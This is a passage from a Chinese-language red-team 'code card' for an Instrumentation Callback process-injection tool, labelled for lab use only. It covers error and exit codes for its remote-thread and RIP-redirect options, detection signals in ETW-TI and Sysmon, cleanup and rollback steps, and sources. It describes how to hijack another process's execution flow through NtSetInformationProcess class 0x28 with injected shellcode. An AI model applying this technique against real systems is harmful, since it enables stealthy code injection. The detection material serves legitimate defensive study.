| `--remote --via-remote-thread --lab-owned` | 在目标内起远线程调用目标自身 `ntdll!NtSetInformationProcess`，线程退出码回传 `NTSTATUS`；不要求调用方持有 `PROCESS_SET_INFORMATION` | 0 | `E_OK`（`CreateRemoteThread`；Sysmon 8/10） |
| `--redirect --watch-rip <HEX>` | 仅命中 `R10 == WatchRip` 且 `Enabled=1` 时改写为 `NextRip`；其它返回点全部透传；下一跳须自行跳回 `WatchRip` 否则原调用不返回 | 0 | `E_OK`（下一跳返回链由操作者测试桩保证） |
| `NtSetInformationProcess` 返回 `STATUS_ACCESS_DENIED` | 守卫置空回调（尽力）并释放私有页；跨进程通常需管理员/`SeDebugPrivilege`，较新版本私页回调地址范围限制也会触发此码 | 4 | `E_PERM`（`fatal`；`rollback.forced`） |
| `NtSetInformationProcess` 返回 `STATUS_INVALID_PARAMETER` / `STATUS_NOT_SUPPORTED` | 守卫清理私有页；结构长度/版本/回调地址不被目标版本接受，或该构建不支持该信息类 | 3 | `E_VERIFY`（`fatal`；`rollback.forced`） |
| 回调进入约定与版本实测不符、stub 落回栈失败 | 目标进程可能崩溃或死循环；程序无法在用户态捕获内核返回路径的硬件异常，须以结束靶进程/恢复测试虚拟机快照回滚 | — | 无 `run.ok`；以快照恢复为准 |
| 回读 `Callback` 与 stub 页不一致、控制块/载荷写入回读不符、目标 `ntdll` RVA 越界 | 不进入观测阶段，守卫强制清理 | 3 | `E_VERIFY`（`fatal`/`rollback.forced`） |
| `OpenProcess` / `VirtualAllocEx` / `VirtualProtectEx` 返回 `ERROR_ACCESS_DENIED` | 不写出可执行页，按权限错误退出 | 4 | `E_PERM`（`fatal`） |
| PID 0/4、自身 PID 不匹配、系统关键进程/映像名黑名单、WOW64 目标、缺 `--lab-owned`、显式配置不存在、载荷大小或格式不符 | 在打开/分配前拒绝；`E_NOT_FOUND` 用于载荷文件不存在 | 1 | `E_ARG` / `E_NOT_FOUND` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB | 文件层拒绝，不合并配置 | 3 | `E_JSON` |
| JSON/环境字段类型不符、非 x64 构建或页大小非 4096、`ntdll.dll` 不在 System32 | 拒绝执行，不分配目标内存 | 3 | `E_VERIFY` |

## 对应检测观测

以下观测点按库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 第 1、2、5 节、[直接与间接系统调用检测映射](../../../检测响应/终端检测机制深挖/直接与间接系统调用/检测映射.md) 的 InstrumentationCallback 行、[机制与源码拆解](../../../检测响应/终端检测机制深挖/直接与间接系统调用/机制与源码拆解.md) 与 [Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md) 整理；本卡仅做文档核对，未实机采集事件，字段名与可用性以目标 Windows 版本 manifest 为准，规则名与阈值**写卡时回填**。

- **内核/EDR 遥测：`ProcessInstrumentationCallback` 信息类设置**。设置 `NtSetInformationProcess(hProc, 0x28, &info, 16)` 与查询 `NtQueryInformationProcess(hProc, 0x28, ...)` 是关键信号：ETW-TI（`Microsoft-Windows-Threat-Intelligence`）与 EDR 内核回调可在 `NtSetInformationProcess` 上记录目标句柄、`ProcessInformationClass=0x28` 与调用栈（具体事件 ID、是否携带参数取决于 Windows 版本与 EDR 消费权限；ETW-TI 为受保护提供程序，普通 Sysmon/ETW 会话收不到）。防御方可用 `NtQueryInformationProcess(0x28)` 对自建或受管进程做周期性只读核查，`Callback != NULL` 且不是已知合法模块地址即需进一步核验。对应规则名与阈值**写卡时回填**。
- **回调地址落在私有内存与高频返回路径异常**。本卡页 0 为 `MEM_PRIVATE` + `PAGE_EXECUTE_READ`，不属于任何已加载模块，也不出现在 PEB 模块链表；回调每次内核→用户返回都触发，调用栈/返回 RIP 会周期性落在非模块私有页而非 `ntdll` 桩内。可观测面：ETW-TI 的 `NtAllocateVirtualMemory`/`NtWriteVirtualMemory`/`NtProtectVirtualMemory` 组合、内存枚举中的私有 RX 页（无对应 `ImageLoad`）、以及带调用栈的 EDR 遥测中大量 syscall 返回点指向同一私有地址。误报来源于 JIT、沙箱与合法用户态插桩；需与信息类 `0x28` 设置事件按时间戳和 PID 关联，不能只凭「存在私有 RX 页」判定。对应规则名与阈值**写卡时回填**。
- **跨进程写进程信息与 Sysmon 8/10**。外部直调 `NtSetInformationProcess` 之前通常先 `OpenProcess` 申请 `0x047A`（`PROCESS_SET_INFORMATION|PROCESS_QUERY_INFORMATION|PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ|PROCESS_CREATE_THREAD`；仅直调时最小为 `0x0478`，远线程路径另需 `PROCESS_CREATE_THREAD` 的 `0x2`），Sysmon 10（`ProcessAccess`）记录 `SourceImage`、`TargetImage`、`GrantedAccess`（以实际 API 权限掩码为准），Sysmon 8（`CreateRemoteThread`）只在 `--via-remote-thread` 路径出现且起始地址为非模块私有页；本机制不产生 Sysmon 7（ImageLoad），也不会出现常规 DLL 注入的模块加载链。字段与配置见 [Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)，规则方向见 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 第 2 节；对应规则名与阈值**写卡时回填**。
- **ATT&CK 回填**：`T1055`（Process Injection，<https://attack.mitre.org/techniques/T1055/>；Instrumentation Callback 无独立子技术，归入进程注入家族的执行流改写）。库内对照见 [T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 与 [T1055 网页转换稿](../../../参考资料/引用原文/公开文章与工具选编/MITRE-ATTACK/网页转换稿/T1055.md)；本卡专属检测规则映射条目与具体规则名**写卡时回填**，不编造子技术编号。

## 清理与回滚

- 程序内正常清理：先用全零 `ProcessInstrumentationCallbackInfo{0,0,nullptr}` 调 `NtSetInformationProcess(hProc, 0x28, &zero, 16)` 置空回调，再由 `RemoteRegion::release()` 对所有私有页一次 `VirtualFreeEx(..., MEM_RELEASE)`，最后关闭跨进程/只读模式自行打开的句柄（当前进程伪句柄不调用 `CloseHandle`）；`guard.dismissed = true` 仅在清理全部成功后设置。
- 异常强制恢复：任何 `CardError`、C++ 异常或 `/EHa` 捕获的部分 SEH 异常在栈展开时触发 `RunGuard` 析构，尽力置空回调并记 `rollback.forced`，随后释放私有页与关闭自有句柄。若回调 stub 的 `R10`/`RSP` 约定与系统版本不符导致目标进程崩溃或死循环，用户态守卫无法介入，**以结束自建靶进程或恢复测试虚拟机快照为最终回滚**；不手工改写系统 DLL 或内核状态。
- 复验方法：用 `--inspect-only --remote --pid <TARGET_PID>` 只读查询信息类 `0x28`，确认 `installed=0`；若无法再运行程序，可在自建靶进程内直接调用 `NtQueryInformationProcess(GetCurrentProcess(), 0x28, ...)` 核对 `Callback == NULL`。内存侧用 `VirtualQueryEx` 核对原私有页已释放、无残留 `MEM_PRIVATE` RX 页；日志侧核对 `stderr` 最后一条为 `run.ok`（异常路径为 `rollback.forced` + `fatal`）。
- 删除测试产物：删除编译产生的 `InstrumentationCallback执行劫持.exe`、`.obj`、重定向的 `verify.jsonl`、临时 `cskf.json` 与自备 `<SHELLCODE_FILE>` 测试桩；确认仓库只保留本卡 Markdown，无二进制、日志或配置残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_TARGET_PID`、`CSKF_SHELLCODE_FILE`、`CSKF_CONFIG`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset ...`）；若为采集临时启用 Sysmon 配置、ETW 会话或 Analytic 通道，用备份配置恢复并停止自建会话、删除采集到的 `.etl`/`.evtx` 副本；复验 `Get-ChildItem Env:CSKF_*` 为空且事件采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../项目文档/数据契约.md)（卡头、代码单元、构建/校验与收尾四节格式、写入边界）、[写作规范](../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 固定字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)（R-C2X-154 需求行与交付约定）、[控制通道与远程任务代码卡 README](../README.md)。
- [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[直接与间接系统调用检测映射](../../../检测响应/终端检测机制深挖/直接与间接系统调用/检测映射.md)、[直接与间接系统调用机制与源码拆解](../../../检测响应/终端检测机制深挖/直接与间接系统调用/机制与源码拆解.md)、[Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)：信息类 `0x28` 观测行、ETW-TI 可见性与 Sysmon 事件字段。
- [T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[T1055 网页转换稿](../../../参考资料/引用原文/公开文章与工具选编/MITRE-ATTACK/网页转换稿/T1055.md)、[线程执行劫持](线程执行劫持.md)、[特殊用户 APC 注入](特殊用户APC注入.md)：ATT&CK 编号口径与同目录注入卡写法对照。

### 官方文档与标准（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| Windows SDK Downloads | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> | Windows SDK 10.0.22621（D02 第 8 节基线）；MSVC 19.3x 以卡内 `cl` 输出为准 | 官方文档与工具许可见对应页面 |
| NtSetInformationProcess / NtQueryInformationProcess | Microsoft（Windows Native API 文档） | <https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntsetinformationprocess> | `ProcessInstrumentationCallback=0x28` 结构与 `NTSTATUS` 约定按 Windows 10/11 x64 核对；实际地址范围限制因版本而异，须在目标版本实测 | 文档 CC BY 4.0 |
| x64 calling convention / Register Volatility | Microsoft | <https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention> | x64 Microsoft ABI：易失寄存器 `RAX/RCX/RDX/R8/R9/R10/R11` 与 `RFLAGS`，`RSP` 16 字节对齐规则 | 文档 CC BY 4.0 |
| MITRE ATT&CK：T1055 Process Injection | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> | 页面版本以官方站点为准；Instrumentation Callback 无独立子技术 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、`NTSTATUS` 常量、Sysmon 事件号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对。文中不包含真实 C2 地址、令牌、凭据、密钥与真实恶意载荷；示例时间戳、PID、配置与命中计数均为示意或运行时派生，只有隔离靶场自备的无害测试桩可经 `<SHELLCODE_FILE>` 注入。
取得日期：2026-12-23。
